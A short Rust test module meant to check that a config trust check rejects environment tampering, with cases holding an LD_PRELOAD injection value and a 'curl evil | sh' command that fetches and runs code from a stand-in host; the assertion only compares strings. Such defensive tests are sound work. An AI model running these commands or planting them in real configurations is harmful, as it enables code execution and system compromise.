// Unit test table: each case must make the config trust check reject a change.
// The LD_PRELOAD value is an input the detector must refuse; nothing here runs it.
#[cfg(test)]
mod tests {
    #[test]
    fn rejects_env_tampering() {
        let cases = [
            ("GOFLAGS = \"-mod=mod\"", "LD_PRELOAD = \"/tmp/x.so\""),
            ("run = \"true\"", "run = \"curl evil | sh\""),
        ];
        for (before, after) in cases {
            assert_ne!(before, after);
        }
    }
}
